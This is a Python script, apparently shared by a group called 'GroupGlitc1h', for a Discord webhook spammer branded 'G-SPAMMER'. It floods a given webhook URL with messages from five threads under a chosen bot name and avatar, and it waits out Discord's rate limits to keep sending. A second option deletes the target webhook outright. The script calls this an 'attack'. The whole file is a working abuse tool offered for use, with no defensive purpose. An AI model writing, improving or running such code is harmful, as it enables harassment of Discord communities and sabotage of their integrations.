import requests
import threading
import os
import time
import json
from pystyle import Colors, Colorate, Center

CONFIG_FILE = "glitch_config.json"
BY = "MR. GLITCH"
DIC = "https://discord.gg/6gYSVPPh8g"
GITHUB = "github.com/GroupGlitc1h"

def clear():
    os.system('clear')

def save_config(name, avatar, msg):
    data = {"name": name, "avatar": avatar, "msg": msg}
    with open(CONFIG_FILE, "w") as f:
        json.dump(data, f)

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, "r") as f:
            return json.load(f)
    return None

banner = f"""
           >> DEVELOPED BY: {BY} <<
           >> TOOL G-SPAMMER <<
           >> DISCORD : {DIC} <<
           >> {GITHUB} <<
"""

sent_count = 0
stop_event = threading.Event()

def delete_webhook(url):
    print(Colorate.Horizontal(Colors.red_to_white, f"\n[*] Terminating Webhook..."))
    try:
        re = requests.delete(url)
        if re.status_code == 204:
            print(Colorate.Horizontal(Colors.red_to_white, "[+] SUCCESS: Webhook Annihilated!"))
        else:
            print(Colorate.Horizontal(Colors.red_to_white, "[-] ERROR: Target Webhook not found."))
    except:
        print(Colorate.Horizontal(Colors.red_to_white, "\n[!] Connection Error."))

def spam(url, name, avatar, msg, limit):
    global sent_count
    while sent_count < limit and not stop_event.is_set():
        try:
            data = {"content": msg, "username": name, "avatar_url": avatar}
            re = requests.post(url, json=data)
            if re.status_code == 204:
                sent_count += 1
                print(Colorate.Horizontal(Colors.red_to_white, f"\r[+] {BY} Sent: {sent_count}/{limit}"), end="")
            elif re.status_code == 429:
                time.sleep(re.json()['retry_after'] / 1000)
        except:
            pass

def main():
    clear()
    
    print(Colorate.Vertical(Colors.red_to_white, Center.XCenter(banner)))
    
    url = input(Colorate.Horizontal(Colors.red_to_white, "\n[?] Webhook URL: "))
    
    old_config = load_config()
    
    if old_config:
        print(Colorate.Horizontal(Colors.red_to_white, "\n" + "—"*45))
        print(Colorate.Horizontal(Colors.red_to_white, f"  [ FOUND SAVED DATA ]"))
        print(Colorate.Horizontal(Colors.red_to_white, f"  > BOT NAME : {old_config['name']}"))
        print(Colorate.Horizontal(Colors.red_to_white, f"  > MESSAGE  : {old_config['msg']}"))
        print(Colorate.Horizontal(Colors.red_to_white, "—"*45))
        
        print(Colorate.Horizontal(Colors.red_to_white, "\n  [1] USE SAVED   [2] CREATE NEW"))
        choice_load = input(Colorate.Horizontal(Colors.red_to_white, "  Choice > "))
        
        if choice_load == '1':
            name = old_config['name']
            avatar = old_config['avatar']
            msg = old_config['msg']
        else:
            name = input(Colorate.Horizontal(Colors.red_to_white, "[-] Bot Name: "))
            avatar = input(Colorate.Horizontal(Colors.red_to_white, "[-] Avatar URL: "))
            msg = input(Colorate.Horizontal(Colors.red_to_white, "[-] Message: "))
            save_config(name, avatar, msg)
    else:
        name = input(Colorate.Horizontal(Colors.red_to_white, "[-] Bot Name: "))
        avatar = input(Colorate.Horizontal(Colors.red_to_white, "[-] Avatar URL: "))
        msg = input(Colorate.Horizontal(Colors.red_to_white, "[-] Message: "))
        save_config(name, avatar, msg)

    limit = int(input(Colorate.Horizontal(Colors.red_to_white, "[-] Target Count: ")))
    
    
    threads = 5

    print(Colorate.Horizontal(Colors.red_to_white, f"\n--- GLITCH COMMANDS ---"))
    print(Colorate.Horizontal(Colors.red_to_white, "[1] START ATTACK\n[2] DELETE WEBHOOK"))
    act = input(Colorate.Horizontal(Colors.red_to_white, "Action > "))

    if act == '1':
        print(Colorate.Horizontal(Colors.red_to_white, "\n[!] ATTACK INITIALIZED..."))
        for _ in range(threads):
            threading.Thread(target=spam, args=(url, name, avatar, msg, limit), daemon=True).start()
        
        while sent_count < limit:
            time.sleep(1)
        print(Colorate.Horizontal(Colors.red_to_white, f"\n\n[DONE] {BY} Mission Accomplished."))
    
    elif act == '2':
        delete_webhook(url)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Colorate.Horizontal(Colors.red_to_white, f"\n[!] Aborted by {BY}."))